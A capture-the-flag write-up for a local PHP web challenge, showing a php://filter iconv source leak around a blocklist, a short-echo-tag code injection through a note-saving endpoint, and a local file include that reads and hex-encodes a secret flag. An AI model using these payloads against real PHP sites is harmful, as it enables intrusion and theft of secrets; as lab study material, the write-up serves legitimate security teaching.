# Open Book: Veil Writeup

*web: medium*

## 1. Initial Recon

handbook v2.2 with a field-notes console. runbook tells us where everything is:

```
Handbook: /var/www/html
Field notes: /var/www/notes — written by the console
Platform secret: /var/www/private/flag — bare value
```

and the router appends `.php` to whatever page name it gets, so the private file is not directly reachable through it.

the home page mentions notes are included by name through the same router using a rotating ops token. so the token has to be somewhere.

![veil home](screenshots/01-home.png)

## 2. Leaking the Router Source

same trick as the other open book ones: `php://filter`. this blocklist blocks `..`, `/etc`, `/proc`, `/dev`, `base64`, `string.`, `dechunk`, `data:`, `expect://`, `phar://` so no base64 filter, but `convert.iconv` still works:

```
http://localhost:8082/?page=php://filter/convert.iconv.UTF-8.UTF-16/resource=/var/www/html/index
```

decode the utf-16 response and we get `index.php` source. the important parts:

```php
const OPS_TOKEN = '7c1e9d84b2a5f36e0c8d4b17a9e2f5c3';
```

when `action=save`, it checks the token, strips `<?php`, `<?PHP`, `?>` and `<script` from the body, then writes it to `/var/www/notes/<random>.php`

after include, output goes through `preg_replace('/rectf26\{[^}]*\}/', 'rectf26{redacted}', $body)`

so the flag gets redacted unless we encode it.

## 3. Writing a Note

the strip list misses the short echo tag `<?=`. and the post-include filter only catches the literal `rectf26{...}` pattern, so hex is enough.

payload body:

```php
<?= bin2hex(file_get_contents('/var/www/private/flag'));
```

saved it:

```
$ curl -s -X POST "http://localhost:8082/?action=save" --data-urlencode "token=7c1e9d84b2a5f36e0c8d4b17a9e2f5c3" --data-urlencode "body=<?= bin2hex(file_get_contents('/var/www/private/flag'));"
{"note":"18978dc4dc58d738"}
```

## 4. Including the Note

the router appends `.php`, so pass the absolute path to the note without the suffix:

```
http://localhost:8082/?page=/var/www/notes/18978dc4dc58d738
```

returns hex:

```
726563746632367b73683072745f746167735f346e645f6234736536345f3472335f346c6c5f7930755f6e3333647d0a
```

![hex flag output](screenshots/02-hex-flag.png)

```
$ echo 726563746632367b73683072745f746167735f346e645f6234736536345f3472335f346c6c5f7930755f6e3333647d0a | xxd -r -p
rectf26{sh0rt_tags_4nd_b4se64_4r3_4ll_y0u_n33d}
```

short tags and base64/hex are all you need.
